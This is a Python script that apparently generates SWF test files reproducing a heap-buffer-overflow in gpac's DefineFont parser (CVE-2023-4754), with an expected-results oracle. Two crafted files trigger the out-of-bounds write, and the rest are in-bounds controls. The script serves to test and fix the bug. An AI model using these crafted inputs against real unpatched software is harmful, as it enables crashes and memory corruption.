#!/usr/bin/env python3
"""Generate SWF DefineFont probe files for gpac.cve-2023-4754.

Usage: python3 swffont_cases.py OUTDIR

The reported failure is an out-of-bounds write in swf_def_font()
(src/scene_manager/swf_parse.c). In the revision==0 branch (SWF tag
DefineFont, code 10) the reader does:

    count = swf_get_16(read);
    ft->nbGlyphs = count / 2;
    offset_table = (u32*)gf_malloc(sizeof(u32) * ft->nbGlyphs);
    offset_table[0] = 0;

When count < 2 the glyph count nbGlyphs is 0, gf_malloc(0) returns a
zero-byte region, and the unconditional write offset_table[0] = 0 is a
heap-buffer-overflow write of size 4. The sibling revision==1 branch
(DefineFont2, code 48, the other caller swf_def_font(read, 1)) already
guards the allocation and the first write with `if (ft->nbGlyphs)`.

The invariant the failure breaks: offset_table[0] is written only when
nbGlyphs >= 1. The faulty state is created when the revision==0 branch
computes nbGlyphs == 0 (count < 2) yet still reaches the write.

Each generated file is a minimal uncompressed SWF (FWS) carrying one font
tag whose glyph count is controlled, leaving the rest of the container
constant. The oracle `class` is for an unpatched (base) build: ASAN for a
DefineFont (revision 0) tag with count < 2 (nbGlyphs 0) and OK otherwise.

Writes OUTDIR/<name>.swf and OUTDIR/expected.tsv (name, class, note).
"""
import struct
import sys
from pathlib import Path


def swf(tagbytes):
    """Wrap tag bytes in a minimal uncompressed SWF container."""
    head = b"FWS" + bytes([6])
    rest = b"\x00"                     # RECT: nbits=0, one byte after align
    rest += struct.pack("<H", 0x0100)  # frame rate (>>8 == 1)
    rest += struct.pack("<H", 0)       # frame count
    rest += tagbytes
    rest += struct.pack("<H", 0)       # End tag (code 0, size 0)
    full = head + struct.pack("<I", 0) + rest
    full = full[:4] + struct.pack("<I", len(full)) + full[8:]
    return full


def tag(code, body):
    short = len(body) if len(body) < 0x3f else 0x3f
    hdr = struct.pack("<H", (code << 6) | short)
    if len(body) >= 0x3f:
        hdr += struct.pack("<I", len(body))
    return hdr + body


def definefont(font_id, count, glyph=b""):
    # DefineFont (code 10), revision 0: fontID u16, count u16, glyph data
    return tag(10, struct.pack("<H", font_id) + struct.pack("<H", count) + glyph)


def definefont2(font_id, nbglyphs, rest=b""):
    # DefineFont2 (code 48), revision 1: fontID u16, flags u8, langcode u8,
    # fontNameLen u8 (0), nbGlyphs u16, then offset/code tables.
    body = struct.pack("<H", font_id) + bytes([0x00, 0x00, 0x00])
    body += struct.pack("<H", nbglyphs) + rest
    return tag(48, body)


# (name, swf bytes, base_class, note)
def build_cases():
    cases = []
    # revision 0 (DefineFont), glyph count count/2
    cases.append(("font0_c0", swf(definefont(1, 0)), "ASAN",
                  "DefineFont rev0 count=0 -> nbGlyphs=0, unguarded offset_table[0] write"))
    cases.append(("font0_c1", swf(definefont(1, 1)), "ASAN",
                  "DefineFont rev0 count=1 -> nbGlyphs=0 (1/2), unguarded offset_table[0] write"))
    cases.append(("font0_c2", swf(definefont(1, 2)), "OK",
                  "DefineFont rev0 count=2 -> nbGlyphs=1, in-bounds write"))
    cases.append(("font0_c3", swf(definefont(1, 3)), "OK",
                  "DefineFont rev0 count=3 -> nbGlyphs=1, in-bounds write"))
    cases.append(("font0_c4", swf(definefont(1, 4)), "OK",
                  "DefineFont rev0 count=4 -> nbGlyphs=2, in-bounds writes"))
    cases.append(("font0_c8", swf(definefont(1, 8)), "OK",
                  "DefineFont rev0 count=8 -> nbGlyphs=4, in-bounds writes"))
    # revision 1 (DefineFont2), the sibling branch already guarded
    cases.append(("font2_g0", swf(definefont2(1, 0)), "OK",
                  "DefineFont2 rev1 nbGlyphs=0, sibling branch already guarded by if(nbGlyphs)"))
    cases.append(("font2_g1", swf(definefont2(1, 1, struct.pack("<H", 0))), "OK",
                  "DefineFont2 rev1 nbGlyphs=1, sibling branch, offset table allocated"))
    return cases


def main():
    outdir = Path(sys.argv[1])
    outdir.mkdir(parents=True, exist_ok=True)
    rows = ["name\tclass\tnote"]
    cases = build_cases()
    for name, data, cls, note in cases:
        (outdir / f"{name}.swf").write_bytes(data)
        rows.append(f"{name}\t{cls}\t{note}")
    (outdir / "expected.tsv").write_text("\n".join(rows) + "\n")
    print(f"oracle: {len(cases)} files")
    for r in rows:
        print(r)


if __name__ == "__main__":
    main()
